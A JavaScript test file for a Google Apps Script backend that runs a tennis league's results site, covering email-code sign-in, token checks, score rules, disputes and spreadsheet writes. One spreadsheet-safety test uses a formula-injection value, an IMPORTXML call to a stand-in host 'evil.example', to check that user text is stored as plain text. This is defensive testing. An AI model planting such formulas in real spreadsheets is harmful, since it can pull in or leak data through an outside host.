// Tests for apps-script/Code.gs: sign-in, permissions, result rules, emails
// and what gets written to the spreadsheet.
import { test, describe, beforeEach } from 'node:test';
import assert from 'node:assert/strict';
import { createGas, seedLeague, signIn, codeFrom } from './gas-fake.mjs';
import { validateScore } from '../../js/scoring.js';

let clock, gas;
const today = () => new Date(clock).toISOString().slice(0, 10);
const daysAgo = (n) => new Date(clock - n * 864e5).toISOString().slice(0, 10);
beforeEach(() => {
  clock = Date.parse('2026-06-15T10:00:00Z');
  gas = createGas({ now: () => clock });
  seedLeague(gas);
});
const ok = (r) => { assert.equal(r.ok, true, r.error); return r.data; };
const err = (r, re) => { assert.equal(r.ok, false, 'expected an error'); assert.match(r.error, re); return r; };
const win = (token, extra = {}) => gas.call('submitResult', {
  token, opponentId: 'oakfield', venue: 'home', matchDate: daysAgo(2), sets: [[6, 3], [6, 4]], ...extra
});

describe('sign in', () => {
  test('a member gets a 6-digit code by email and can sign in with it', () => {
    ok(gas.call('sendCode', { email: '  CAPTAIN.sutton@example.com' }));
    assert.equal(gas.sent.length, 1);
    assert.equal(gas.sent[0].to, 'captain.sutton@example.com');
    const code = codeFrom(gas.sent[0]);
    assert.match(code, /^\d{6}$/);
    assert.match(gas.sent[0].htmlBody, new RegExp(code));
    const s = ok(gas.call('verifyCode', { email: 'captain.sutton@example.com', code }));
    assert.equal(s.email, 'captain.sutton@example.com');
    assert.ok(s.expires > clock + 29 * 864e5);
    const profile = ok(gas.call('getProfile', { token: s.token }));
    assert.deepEqual(profile, { email: 'captain.sutton@example.com', fullName: 'Sam Sutton', role: 'captain',
      teamId: 'sutton', teamName: 'Sutton Tennis Club', division: 'Division 1' });
  });

  test('someone not on the members list gets no email', () => {
    const r = err(gas.call('sendCode', { email: 'stranger@example.com' }), /isn't on the league's members list/);
    assert.equal(r.code, 'not_member');
    assert.equal(gas.sent.length, 0);
  });

  test('a code works once, and only for its own email', () => {
    ok(gas.call('sendCode', { email: 'captain.sutton@example.com' }));
    const code = codeFrom(gas.sent[0]);
    err(gas.call('verifyCode', { email: 'captain.oakfield@example.com', code }), /wrong or has expired/);
    ok(gas.call('verifyCode', { email: 'captain.sutton@example.com', code }));
    err(gas.call('verifyCode', { email: 'captain.sutton@example.com', code }), /wrong or has expired/);
  });

  test('codes expire after 10 minutes', () => {
    ok(gas.call('sendCode', { email: 'captain.sutton@example.com' }));
    clock += 11 * 60e3;
    err(gas.call('verifyCode', { email: 'captain.sutton@example.com', code: codeFrom(gas.sent[0]) }), /wrong or has expired/);
  });

  test('five wrong guesses throw the code away', () => {
    ok(gas.call('sendCode', { email: 'captain.sutton@example.com' }));
    const code = codeFrom(gas.sent[0]);
    const wrong = code === '000000' ? '111111' : '000000';
    for (let i = 0; i < 4; i++) err(gas.call('verifyCode', { email: 'captain.sutton@example.com', code: wrong }), /wrong or has expired/);
    err(gas.call('verifyCode', { email: 'captain.sutton@example.com', code: wrong }), /Too many wrong codes/);
    err(gas.call('verifyCode', { email: 'captain.sutton@example.com', code }), /wrong or has expired/);
  });

  test('code emails are rate limited per address', () => {
    ok(gas.call('sendCode', { email: 'captain.sutton@example.com' }));
    err(gas.call('sendCode', { email: 'captain.sutton@example.com' }), /less than a minute ago/);
    for (let i = 0; i < 4; i++) { clock += 61e3; ok(gas.call('sendCode', { email: 'captain.sutton@example.com' })); }
    clock += 61e3;
    err(gas.call('sendCode', { email: 'captain.sutton@example.com' }), /Too many codes/);
    ok(gas.call('sendCode', { email: 'captain.oakfield@example.com' }));
    clock += 3601e3;
    ok(gas.call('sendCode', { email: 'captain.sutton@example.com' }));
  });

  test("sign-in codes stop before they use up the emails results need", () => {
    gas.state.quota = 15;
    err(gas.call('sendCode', { email: 'captain.sutton@example.com' }), /email allowance/);
    assert.equal(gas.sent.length, 0);
  });

  test('a tampered, expired or foreign token is refused', () => {
    const token = signIn(gas, 'captain.sutton@example.com');
    ok(gas.call('listTeams', { token }));
    const [payload, sig] = token.split('.');
    const forged = Buffer.from(JSON.stringify({ e: 'captain.oakfield@example.com', x: clock + 1e9 })).toString('base64url');
    for (const bad of [undefined, '', 'x', `${forged}.${sig}`, `${payload}.${sig.slice(0, -2)}AA`, `${payload}.`]) {
      const r = err(gas.call('listTeams', { token: bad }), /sign-in has expired/);
      assert.equal(r.code, 'auth');
    }
    const other = createGas({ now: () => clock });
    seedLeague(other);
    err(other.call('listTeams', { token }), /sign-in has expired/); // signed by a different spreadsheet's secret
    clock += 31 * 864e5;
    err(gas.call('listTeams', { token }), /sign-in has expired/);
  });

  test('removing someone from the Members tab locks them out at once', () => {
    const token = signIn(gas, 'captain.sutton@example.com');
    gas.sheet('Members').rows.splice(1, 1);
    const r = err(gas.call('getLeague', { token }), /members list/);
    assert.equal(r.code, 'auth');
    assert.equal(ok(gas.call('getProfile', { token })), null);
  });

  test('signEveryoneOut invalidates every token', () => {
    const token = signIn(gas, 'captain.sutton@example.com');
    gas.context.signEveryoneOut();
    err(gas.call('listTeams', { token }), /sign-in has expired/);
  });

  test('every data action needs a sign-in', () => {
    for (const action of ['getLeague', 'listTeams', 'listResults', 'submitResult', 'respond', 'getProfile']) {
      assert.equal(gas.call(action, {}).code, 'auth', action);
    }
    err(gas.call('setup'), /Unknown action/);
    err(gas.call('constructor'), /Unknown action/);
    err(gas.raw('not json'), /Bad request/);
  });
});

describe('reading the league', () => {
  test('league settings, seasons and teams', () => {
    const token = signIn(gas, 'viewer@example.com');
    assert.deepEqual(ok(gas.call('getLeague', { token })), { name: 'Sutton & District Tennis League', currentSeason: '2026', seasons: ['2026'] });
    const teams = ok(gas.call('listTeams', { token }));
    assert.deepEqual(teams.map((t) => t.name), ['Hillview Racquets', 'Oakfield LTC', 'Old Club', 'Riverside LTC', 'Sutton Tennis Club']);
    assert.deepEqual(teams.find((t) => t.id === 'old').active, false);
    assert.deepEqual(teams.find((t) => t.id === 'hillview').active, true);
  });

  test('results hide email addresses and void rows', () => {
    const token = signIn(gas, 'captain.sutton@example.com');
    const id = ok(win(token));
    const viewer = signIn(gas, 'viewer@example.com');
    const [r] = ok(gas.call('listResults', { token: viewer, season: '2026' }));
    assert.deepEqual(Object.keys(r).sort(), ['awayTeamId', 'disputeReason', 'division', 'homeTeamId', 'id', 'matchDate',
      'respondedAt', 'season', 'sets', 'status', 'submittedAt', 'unfinished', 'winnerTeamId']);
    assert.equal(JSON.stringify(r).includes('@'), false);
    assert.equal(r.id, id);
    assert.deepEqual(r.sets, [[6, 3], [6, 4]]);
    gas.sheet('Results').rows[1][8] = 'void';
    assert.deepEqual(ok(gas.call('listResults', { token: viewer, season: '2026' })), []);
  });

  test('an organiser correcting the score in the Sheet moves the win', () => {
    const token = signIn(gas, 'captain.sutton@example.com');
    ok(win(token));
    gas.sheet('Results').rows[1][7] = '3-6, 4-6';
    const [r] = ok(gas.call('listResults', { token, season: '2026' }));
    assert.equal(r.winnerTeamId, 'oakfield');
  });
});

describe('logging a result', () => {
  let sutton;
  beforeEach(() => { sutton = signIn(gas, 'captain.sutton@example.com'); gas.sent.length = 0; });

  test('the winner logs it: saved as pending, losing captains emailed', () => {
    const id = ok(win(sutton, { venue: 'away', sets: [[4, 6], [6, 3], [0, 1]] }));
    const [row] = gas.sheet('Results').objects();
    assert.equal(row['Result ID'], id);
    assert.equal(row['Home team'], 'oakfield');
    assert.equal(row['Away team'], 'sutton');
    assert.equal(row.Winner, 'sutton');
    assert.equal(row['Score (home first)'], '4-6, 6-3, 0-1');
    assert.equal(row['Match date'], daysAgo(2));
    assert.equal(row.Status, 'pending');
    assert.equal(row['Submitted by'], 'captain.sutton@example.com');
    assert.equal(row.Season, '2026');
    assert.equal(gas.sent.length, 1);
    assert.equal(gas.sent[0].to, 'captain.oakfield@example.com,vice.oakfield@example.com');
    assert.equal(gas.sent[0].subject, 'Please confirm: Sutton Tennis Club beat Oakfield LTC');
    assert.match(gas.sent[0].htmlBody, /Open the league site/);
    assert.equal(gas.sheet('Email log').objects().at(-1).Outcome, 'sent');
  });

  test('the loser cannot log it, and the score decides who won', () => {
    err(win(sutton, { sets: [[3, 6], [4, 6]] }), /That score is a win for Oakfield LTC/);
    assert.equal(gas.sheet('Results').objects().length, 0);
  });

  test('viewers cannot log results', () => {
    const viewer = signIn(gas, 'viewer@example.com');
    err(win(viewer), /Only team captains/);
  });

  test('opponent, venue and date are checked', () => {
    err(win(sutton, { opponentId: 'sutton' }), /own team/);
    err(win(sutton, { opponentId: 'riverside' }), /different division/);
    err(win(sutton, { opponentId: 'old' }), /valid opponent/);
    err(win(sutton, { opponentId: 'nobody' }), /valid opponent/);
    err(win(sutton, { venue: 'neutral' }), /home or away/);
    err(win(sutton, { matchDate: '15/06/2026' }), /date the match was played/);
    err(win(sutton, { matchDate: daysAgo(-3) }), /date the match was played/);
    err(win(sutton, { matchDate: daysAgo(400) }), /date the match was played/);
    ok(win(sutton, { matchDate: today() }));
  });

  test('bad scores are refused', () => {
    err(win(sutton, { sets: [[6, 5], [6, 0]] }), /Set 1 score 6-5 isn't valid/);
    err(win(sutton, { sets: [[6, 3], [4, 6]] }), /championship tiebreak/);
    err(win(sutton, { sets: [[6, 3], [6, 4], [1, 0]] }), /No championship tiebreak/);
    err(win(sutton, { sets: [[6, 3], [4, 6], [10, 7]] }), /enter 1 for the team that won it/);
    err(win(sutton, { sets: [[6, 3], [4, 6], [1, 1]] }), /enter 1 for the team that won it/);
    err(win(sutton, { sets: [['6', 3], [6, 4]] }), /whole numbers/);
    err(win(sutton, { sets: 'six-love' }), /scores for sets 1 and 2|whole numbers/);
    err(win(sutton, { sets: null }), /scores for sets 1 and 2/);
  });

  test('the same fixture cannot be logged twice on one day', () => {
    ok(win(sutton));
    err(win(sutton, { venue: 'away', sets: [[3, 6], [4, 6]] }), /already been logged/);
    ok(win(sutton, { matchDate: daysAgo(3) }));
  });

  test('ten results a day per team at most', () => {
    for (let i = 0; i < 10; i++) ok(win(sutton, { matchDate: daysAgo(i + 1) }));
    err(win(sutton, { matchDate: daysAgo(20) }), /10 results in the last 24 hours/);
    clock += 864e5 + 1000;
    ok(win(sutton, { matchDate: daysAgo(20) }));
  });

  test('a broken mailbox does not lose the result', () => {
    gas.state.mailBroken = true;
    ok(win(sutton));
    assert.equal(gas.sheet('Results').objects().length, 1);
    assert.match(gas.sheet('Email log').objects().at(-1).Outcome, /^error: Service invoked/);
  });

  test('a busy spreadsheet gives a clear message', () => {
    gas.state.lockFree = false;
    err(win(sutton), /busy/);
  });
});

describe('confirming a result', () => {
  let id, oak;
  beforeEach(() => {
    id = ok(win(signIn(gas, 'captain.sutton@example.com')));
    oak = signIn(gas, 'captain.oakfield@example.com');
    gas.sent.length = 0;
  });

  test('the losing captain confirms; only the player who logged it is emailed', () => {
    gas.sheet('Members').appendRow(['partner.sutton@example.com', 'Pat Partner', 'captain', 'sutton']);
    assert.equal(ok(gas.call('respond', { token: oak, resultId: id, decision: 'confirm' })), 'confirmed');
    const [row] = gas.sheet('Results').objects();
    assert.equal(row.Status, 'confirmed');
    assert.equal(row['Responded by'], 'captain.oakfield@example.com');
    assert.deepEqual(gas.sent.map((m) => m.to), ['captain.sutton@example.com'], 'not the partner, not the league');
    assert.equal(gas.sent[0].subject, 'Your result was confirmed: Sutton Tennis Club v Oakfield LTC');
    err(gas.call('respond', { token: oak, resultId: id, decision: 'dispute', reason: 'x' }), /already been confirmed/);
  });

  test('a dispute needs a reason, which reaches the league', () => {
    err(gas.call('respond', { token: oak, resultId: id, decision: 'dispute', reason: '  ' }), /say what is wrong/);
    ok(gas.call('respond', { token: oak, resultId: id, decision: 'dispute', reason: 'It was <b>6-2</b> in the 2nd' }));
    const [row] = gas.sheet('Results').objects();
    assert.equal(row.Status, 'disputed');
    assert.equal(row['Dispute reason'], 'It was <b>6-2</b> in the 2nd');
    assert.match(gas.sent[0].htmlBody, /It was &lt;b&gt;6-2&lt;\/b&gt; in the 2nd/);
  });

  test('only the other team can respond', () => {
    for (const email of ['captain.sutton@example.com', 'captain.hillview@example.com', 'viewer@example.com']) {
      clock += 61e3; // past the one-code-a-minute limit
      err(gas.call('respond', { token: signIn(gas, email), resultId: id, decision: 'confirm' }), /Only the other team's captain/);
    }
    err(gas.call('respond', { token: oak, resultId: 'nope', decision: 'confirm' }), /not found/);
    err(gas.call('respond', { token: oak, resultId: id, decision: 'approve' }), /confirm or dispute/);
    assert.equal(gas.sheet('Results').objects()[0].Status, 'pending');
  });
});

describe('spreadsheet safety', () => {
  test('text from the website is never turned into a formula, number or date', () => {
    const id = ok(win(signIn(gas, 'captain.sutton@example.com')));
    const oak = signIn(gas, 'captain.oakfield@example.com');
    ok(gas.call('respond', { token: oak, resultId: id, decision: 'dispute', reason: '=IMPORTXML("https://evil.example","//a")' }));
    const cells = gas.sheet('Results').rows.flat().concat(gas.sheet('Email log').rows.flat());
    assert.equal(cells.some((c) => c instanceof gas.Formula), false, 'no formulas');
    assert.equal(gas.sheet('Results').rows.slice(1).flat().some((c) => c instanceof Date || typeof c === 'number'), false, 'no dates or numbers');
    assert.equal(gas.sheet('Results').objects()[0]['Dispute reason'], '=IMPORTXML("https://evil.example","//a")');
  });

  test('setup is safe to run again and refuses an old-style sheet', () => {
    gas.context.setup();
    assert.equal(gas.sheet('Teams').objects().length, 5);
    assert.equal(gas.sheet('Sheet1'), null);
    const fresh = createGas();
    fresh.sheets.insertSheet('Teams').appendRow(['teamId', 'name']);
    assert.throws(() => fresh.context.setup(), /missing the columns: Team ID/);
  });

  test('the session secret lives in Script Properties, not the Sheet', () => {
    const secret = gas.props.get('SESSION_SECRET');
    assert.ok(secret && secret.length >= 64);
    const everything = gas.sheets.getSheets().flatMap((s) => s.rows.flat()).join(' ');
    assert.equal(everything.includes(secret), false);
  });
});

test('server and website agree on every score', () => {
  const values = [0, 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12];
  const sets = [];
  for (const h of [0, 4, 5, 6, 7]) for (const a of [0, 4, 5, 6, 7]) sets.push([h, a]);
  const tbs = [];
  for (const h of values) for (const a of values) tbs.push([h, a]);
  const outcome = (f) => { try { return f(); } catch (e) { return `error: ${e.message}`; } };
  let checked = 0;
  for (const s1 of sets) for (const s2 of sets) for (const third of [null, ...tbs]) {
    const score = third ? [s1, s2, third] : [s1, s2];
    const web = outcome(() => validateScore(score).winner);
    const server = outcome(() => gas.context.scoreWinner(score));
    assert.equal(server, web, JSON.stringify(score));
    checked++;
  }
  assert.ok(checked > 90000);
  // Unfinished matches: completed sets only.
  for (const s1 of sets) for (const s2 of [null, ...sets]) for (const third of [null, [1, 0]]) {
    const score = [s1, s2, third].filter(Boolean);
    const web = outcome(() => validateScore(score, { unfinished: true }).winner ?? 'level');
    const server = outcome(() => gas.context.scoreOutcome_(score, true));
    assert.equal(server, web, 'unfinished ' + JSON.stringify(score));
  }
  assert.equal(outcome(() => gas.context.scoreOutcome_([], true)), outcome(() => validateScore([], { unfinished: true })));
});

describe('unfinished matches', () => {
  let sutton, oak;
  const unfinished = (token, sets, extra = {}) => win(token, { sets, unfinished: true, ...extra });
  beforeEach(() => {
    sutton = signIn(gas, 'captain.sutton@example.com');
    clock += 61e3;
    oak = signIn(gas, 'captain.oakfield@example.com');
    gas.sent.length = 0;
  });

  test('one set up: the team ahead logs it, the other team confirms', () => {
    err(unfinished(oak, [[4, 6]], { opponentId: 'sutton' }), /Sutton Tennis Club were a set up, so their captain logs it/);
    const id = ok(unfinished(sutton, [[6, 4]]));
    const [row] = gas.sheet('Results').objects();
    assert.equal(row.Unfinished, 'yes');
    assert.equal(row.Winner, 'sutton');
    assert.equal(row['Score (home first)'], '6-4');
    assert.equal(gas.sent[0].subject, 'Please confirm: Sutton Tennis Club v Oakfield LTC (unfinished)');
    assert.match(gas.sent[0].htmlBody, /Unfinished, Sutton Tennis Club a set up/);
    assert.equal(ok(gas.call('respond', { token: oak, resultId: id, decision: 'confirm' })), 'confirmed');
    const listed = ok(gas.call('listResults', { token: oak, season: '2026' })).find((x) => x.id === id);
    assert.equal(listed.unfinished, true);
    assert.equal(listed.winnerTeamId, 'sutton');
  });

  test('one set all: no winner, logged as the home team, confirmed by the other team', () => {
    const id = ok(unfinished(sutton, [[6, 4], [3, 6]], { venue: 'away' }));
    const [row] = gas.sheet('Results').objects();
    assert.equal(row.Winner, '');
    assert.equal(row['Home team'], 'sutton', 'the team logging it is always home');
    assert.match(gas.sent[0].htmlBody, /Unfinished at one set all/);
    assert.deepEqual(gas.sent[0].to.split(','), ['captain.oakfield@example.com', 'vice.oakfield@example.com'], 'the other team, not the logger');
    err(gas.call('respond', { token: sutton, resultId: id, decision: 'confirm' }), /Only the other team's captain/);
    assert.equal(ok(gas.call('respond', { token: oak, resultId: id, decision: 'confirm' })), 'confirmed');
    assert.equal(gas.sent.at(-1).to, 'captain.sutton@example.com');
  });

  test('only completed sets, and never a finished score', () => {
    err(unfinished(sutton, []), /at least set 1/);
    err(unfinished(sutton, [[5, 3]]), /isn't a completed set/);
    err(unfinished(sutton, [[6, 4], [6, 2]]), /turn off 'Unfinished match'/);
    err(unfinished(sutton, [[6, 4], [3, 6], [1, 0]]), /no championship tiebreak/);
    err(win(sutton, { sets: [[6, 4]] }), /sets 1 and 2/, 'a finished match still needs two sets');
  });

  test('an older sheet gets the Unfinished column when first needed', () => {
    const results = gas.sheet('Results');
    results.rows.forEach((r) => r.pop());
    assert.ok(!results.rows[0].includes('Unfinished'));
    ok(unfinished(sutton, [[6, 4]]));
    assert.equal(results.rows[0].at(-1), 'Unfinished');
    assert.equal(results.objects()[0].Unfinished, 'yes');
  });

  test('a disputed unfinished result is corrected as unfinished', () => {
    gas.sheet('Members').appendRow(['secretary@example.com', 'Sue Secretary', 'admin', '']);
    const id = ok(unfinished(sutton, [[6, 4]]));
    ok(gas.call('respond', { token: oak, resultId: id, decision: 'dispute', reason: 'We were a set all' }));
    clock += 61e3;
    const admin = signIn(gas, 'secretary@example.com');
    err(gas.call('resolveDispute', { token: admin, resultId: id, decision: 'correct', sets: [[6, 4], [3, 6], [1, 0]] }), /no championship tiebreak/);
    ok(gas.call('resolveDispute', { token: admin, resultId: id, decision: 'correct', sets: [[6, 4], [3, 6]] }));
    const listed = ok(gas.call('listResults', { token: admin, season: '2026' })).find((x) => x.id === id);
    assert.deepEqual([listed.status, listed.winnerTeamId, listed.unfinished], ['confirmed', '', true]);
    assert.match(gas.sent.at(-1).subject, /Sutton Tennis Club v Oakfield LTC \(unfinished\) \(score corrected\)/);
  });
});

test('results logged with a points tiebreak (e.g. 10-8) are read as 1-0', () => {
  const id = ok(win(signIn(gas, 'captain.sutton@example.com'), { sets: [[6, 3], [4, 6], [1, 0]] }));
  const sheet = gas.sheet('Results');
  const row = sheet.rows.findIndex((r) => r[0] === id) + 1;
  const col = sheet.rows[0].indexOf('Score (home first)') + 1;
  for (const [text, sets, winner] of [['6-3, 4-6, 8-10', [[6, 3], [4, 6], [0, 1]], 'oakfield'], ['6-3, 4-6, [12-10]', [[6, 3], [4, 6], [1, 0]], 'sutton']]) {
    sheet.getRange(row, col).setValue("'" + text);
    const r = ok(gas.call('listResults', { token: signIn(gas, 'viewer@example.com'), season: '2026' })).find((x) => x.id === id);
    assert.deepEqual(r.sets, sets);
    assert.equal(r.winnerTeamId, winner);
    clock += 61e3;
  }
});

describe('test data', () => {
  const snapshot = () => Object.fromEntries(['Settings', 'Teams', 'Members', 'Results'].map((t) => [t, JSON.stringify(gas.sheet(t).rows)]));

  test('loadTestData sets up a playable test league for the owner', () => {
    gas.context.loadTestData();
    const teams = gas.sheet('Teams').objects().filter((t) => t['Team ID'].startsWith('test-'));
    assert.equal(teams.length, 4);
    assert.ok(teams.every((t) => t.Active === true));
    const members = gas.sheet('Members').objects().filter((m) => m.Email.includes('+test-'));
    assert.deepEqual(members.map((m) => m.Email).sort(), ['owner+test-east@example.com', 'owner+test-north@example.com',
      'owner+test-south@example.com', 'owner+test-viewer@example.com', 'owner+test-west@example.com']);
    const settings = Object.fromEntries(gas.sheet('Settings').objects().map((r) => [r.Setting, r.Value]));
    assert.equal(settings['League name'], 'Test Tennis League');
    assert.equal(settings['League emails'], 'owner+test-league@example.com');

    // The test captains can use the site end to end.
    const north = signIn(gas, 'owner+test-north@example.com');
    const results = ok(gas.call('listResults', { token: north, season: '2026' })).filter((r) => r.homeTeamId.startsWith('test-'));
    assert.equal(results.length, 2);
    assert.ok(results.every((r) => r.status === 'confirmed'));
    const id = ok(gas.call('submitResult', { token: north, opponentId: 'test-east', venue: 'home', matchDate: daysAgo(1), sets: [[6, 1], [6, 1]] }));
    ok(gas.call('respond', { token: signIn(gas, 'owner+test-east@example.com'), resultId: id, decision: 'confirm' }));
    assert.throws(() => gas.context.loadTestData(), /already loaded/);
  });

  test('clearTestData removes every trace and keeps the real league', () => {
    const real = ok(win(signIn(gas, 'captain.sutton@example.com'))); // a real result
    const before = snapshot();
    const realLog = gas.sheet('Email log').rows.length;
    gas.context.loadTestData();
    clock += 61e3;
    const north = signIn(gas, 'owner+test-north@example.com');
    const id = ok(gas.call('submitResult', { token: north, opponentId: 'test-south', venue: 'away', matchDate: daysAgo(1), sets: [[3, 6], [2, 6]] }));
    ok(gas.call('respond', { token: signIn(gas, 'owner+test-south@example.com'), resultId: id, decision: 'dispute', reason: 'test' }));
    gas.sheet('Settings').rows.push(gas.sheet('Settings').rows.splice(1, 1)[0]); // organiser reorders a row

    gas.context.clearTestData();
    const after = snapshot();
    assert.equal(after.Teams, before.Teams);
    assert.equal(after.Members, before.Members);
    assert.equal(after.Results, before.Results);
    const settings = (rows) => JSON.stringify(JSON.parse(rows).slice(1).map((r) => [r[0], String(r[1])]).sort());
    assert.equal(settings(after.Settings), settings(before.Settings));
    assert.equal(gas.sheet('Email log').rows.length, realLog, 'only test emails removed from the log');
    assert.equal(gas.sheet('Results').objects()[0]['Result ID'], real);
    err(gas.call('listTeams', { token: north }), /sign-in has expired/); // everyone signed out
    gas.context.loadTestData(); // and it can be loaded again
  });
});

describe('resolving disputes', () => {
  // A disputed Sutton v Oakfield result (Sutton logged a 6-3, 6-4 home win).
  const disputed = () => {
    const id = ok(win(signIn(gas, 'captain.sutton@example.com')));
    clock += 61e3;
    ok(gas.call('respond', { token: signIn(gas, 'captain.oakfield@example.com'), resultId: id, decision: 'dispute', reason: 'We won the second set' }));
    gas.sheet('Members').appendRow(['secretary@example.com', 'Sue Secretary', 'admin', '']);
    clock += 61e3;
    return { id, admin: signIn(gas, 'secretary@example.com') };
  };
  const row = (id) => gas.sheet('Results').objects().find((r) => r['Result ID'] === id);
  const table = (token) => ok(gas.call('listResults', { token, season: '2026' }));

  test('only admins can resolve, and not for their own team', () => {
    const { id } = disputed();
    clock += 61e3;
    err(gas.call('resolveDispute', { token: signIn(gas, 'captain.hillview@example.com'), resultId: id, decision: 'confirm' }), /Only league admins/);
    err(gas.call('resolveDispute', { token: signIn(gas, 'viewer@example.com'), resultId: id, decision: 'confirm' }), /Only league admins/);
    err(gas.call('resolveDispute', { token: signIn(gas, 'vice.oakfield@example.com'), resultId: id, decision: 'confirm' }), /involving your own team/);
    err(gas.call('resolveDispute', { resultId: id, decision: 'confirm' }), /sign in/i);
    assert.equal(row(id).Status, 'disputed');
  });

  test('confirm as logged: counts in the table, the two players involved emailed, audit trail kept', () => {
    const { id, admin } = disputed();
    gas.sent.length = 0;
    assert.equal(ok(gas.call('resolveDispute', { token: admin, resultId: id, decision: 'confirm', note: 'Checked the scorecard' })), 'confirmed');
    const r = row(id);
    assert.equal(r.Status, 'confirmed');
    assert.equal(r['Score (home first)'], '6-3, 6-4');
    assert.equal(r['Resolved by'], 'secretary@example.com');
    assert.ok(r['Resolved at']);
    assert.equal(r['Resolution note'], 'Checked the scorecard');
    assert.equal(table(admin).find((x) => x.id === id).status, 'confirmed');
    assert.equal(gas.sent.length, 1);
    const to = gas.sent[0].to.split(',');
    assert.deepEqual(to.sort(), ['captain.oakfield@example.com', 'captain.sutton@example.com'], 'who logged it and who disputed it');
    assert.match(gas.sent[0].subject, /Dispute resolved: Sutton Tennis Club beat Oakfield LTC/);
    assert.match(gas.sent[0].htmlBody, /Checked the scorecard/);
    err(gas.call('resolveDispute', { token: admin, resultId: id, decision: 'void' }), /no longer disputed/);
  });

  test('correct the score: the winner can flip', () => {
    const { id, admin } = disputed();
    err(gas.call('resolveDispute', { token: admin, resultId: id, decision: 'correct', sets: [[6, 3], [6, 6]] }), /.+/);
    assert.equal(row(id).Status, 'disputed');
    gas.sent.length = 0;
    ok(gas.call('resolveDispute', { token: admin, resultId: id, decision: 'correct', sets: [[6, 3], [4, 6], [0, 1]] }));
    const r = row(id);
    assert.equal(r.Status, 'confirmed');
    assert.equal(r['Score (home first)'], '6-3, 4-6, 0-1');
    const listed = table(admin).find((x) => x.id === id);
    assert.equal(listed.winnerTeamId, 'oakfield');
    assert.deepEqual(listed.sets, [[6, 3], [4, 6], [0, 1]]);
    assert.match(gas.sent[0].subject, /Oakfield LTC beat Sutton Tennis Club \(score corrected\)/);
    assert.match(gas.sent[0].htmlBody, /originally logged as 6-3, 6-4/);
  });

  test('void: drops out and the match can be logged again', () => {
    const { id, admin } = disputed();
    assert.equal(ok(gas.call('resolveDispute', { token: admin, resultId: id, decision: 'void', note: '<b>wrong date</b>' })), 'void');
    assert.equal(row(id).Status, 'void');
    assert.ok(!table(admin).some((x) => x.id === id));
    assert.match(gas.sent.at(-1).subject, /Result voided/);
    assert.ok(!gas.sent.at(-1).htmlBody.includes('<b>wrong'), 'note is escaped');
    clock += 61e3;
    ok(win(signIn(gas, 'captain.sutton@example.com'))); // same fixture and date allowed again
  });

  test('a sheet made before this feature gets the new columns added', () => {
    const results = gas.sheet('Results');
    const width = results.rows[0].length;
    results.rows.forEach((r) => r.splice(width - 4, 4)); // remove Resolved by / at / note, Unfinished
    const { id, admin } = disputed();
    ok(gas.call('resolveDispute', { token: admin, resultId: id, decision: 'confirm', note: '=1+1' }));
    assert.deepEqual(results.rows[0].slice(-4), ['Resolved by', 'Resolved at', 'Resolution note', 'Unfinished']);
    assert.equal(row(id)['Resolution note'], '=1+1', 'stored as text, not a formula');
    gas.context.setup(); // and setup() no longer refuses it
  });
});

test('a dispute emails the league admins who can resolve it, with a link to the Disputes page', () => {
  gas.sheet('Members').appendRow(['secretary@example.com', 'Sue Secretary', 'admin', '']);
  gas.sheet('Members').appendRow(['chair.hillview@example.com', 'Chris Chair', 'admin', 'hillview']);
  const id = ok(win(signIn(gas, 'captain.sutton@example.com'))); // Sutton beat Oakfield; vice.oakfield is an Oakfield admin
  clock += 61e3;
  gas.sent.length = 0;
  ok(gas.call('respond', { token: signIn(gas, 'captain.oakfield@example.com'), resultId: id, decision: 'dispute', reason: 'Wrong <score>' }));
  const mail = gas.sent.find((m) => /Dispute to resolve/.test(m.subject));
  assert.ok(mail, 'admins emailed');
  assert.deepEqual(mail.to.split(',').sort(), ['chair.hillview@example.com', 'secretary@example.com'], 'not the Oakfield admin');
  assert.match(mail.subject, /Dispute to resolve: Sutton Tennis Club v Oakfield LTC/);
  assert.match(mail.htmlBody, /href="https:\/\/example\.github\.io\/league\/#\/disputes"/);
  assert.match(mail.htmlBody, /Resolve on the Disputes page/);
  assert.match(mail.htmlBody, /Wrong &lt;score&gt;/);

  // Confirmations don't email the admins.
  const id2 = ok(win(signIn(gas, 'captain.sutton@example.com'), { opponentId: 'hillview' }));
  clock += 61e3;
  gas.sent.length = 0;
  ok(gas.call('respond', { token: signIn(gas, 'captain.hillview@example.com'), resultId: id2, decision: 'confirm' }));
  assert.ok(!gas.sent.some((m) => /Dispute to resolve/.test(m.subject)));
});


describe('daily summary for the league', () => {
  const summaries = () => gas.sent.filter((m) => /daily summary/.test(m.subject));

  test('installDailySummary schedules one evening run, and running it again replaces it', () => {
    gas.context.installDailySummary();
    gas.context.installDailySummary();
    assert.deepEqual(gas.state.triggers.map((t) => [t.fn, t.everyDays, t.atHour]), [['sendDailySummary', 1, 20]]);
    gas.context.removeDailySummary();
    assert.equal(gas.state.triggers.length, 0);
  });

  test('summarises confirmed, disputed and resolved results once, and stays quiet on empty days', () => {
    assert.equal(gas.context.sendDailySummary(), false, 'nothing to report, nothing sent');
    const sutton = signIn(gas, 'captain.sutton@example.com');
    const a = ok(win(sutton));
    const b = ok(win(sutton, { opponentId: 'hillview' }));
    clock += 61e3;
    ok(gas.call('respond', { token: signIn(gas, 'captain.oakfield@example.com'), resultId: a, decision: 'confirm' }));
    clock += 61e3;
    ok(gas.call('respond', { token: signIn(gas, 'captain.hillview@example.com'), resultId: b, decision: 'dispute', reason: 'Set 2 was <7-5>' }));
    clock += 3600e3;
    gas.sent.length = 0;
    assert.equal(gas.context.sendDailySummary(), true);
    const [mail] = summaries();
    assert.equal(mail.to, 'league-secretary@example.com,results@example.com');
    assert.match(mail.subject, /daily summary \(1 confirmed, 1 disputed\)/);
    assert.match(mail.htmlBody, /Confirmed \(1\)[\s\S]*Sutton Tennis Club v Oakfield LTC/);
    assert.match(mail.htmlBody, /Disputed \(1\)[\s\S]*Set 2 was &lt;7-5&gt;/);
    assert.match(mail.htmlBody, /1 disputed result is still waiting/);

    // Next day: the dispute is resolved; only that is reported.
    clock += 864e5;
    gas.sheet('Members').appendRow(['secretary@example.com', 'Sue Secretary', 'admin', '']);
    ok(gas.call('resolveDispute', { token: signIn(gas, 'secretary@example.com'), resultId: b, decision: 'void', note: 'Replay it' }));
    clock += 3600e3;
    gas.sent.length = 0;
    gas.context.sendDailySummary();
    const [next] = summaries();
    assert.match(next.subject, /\(1 resolved\)/);
    assert.match(next.htmlBody, /Disputes resolved \(1\)[\s\S]*Voided by secretary@example.com: Replay it/);
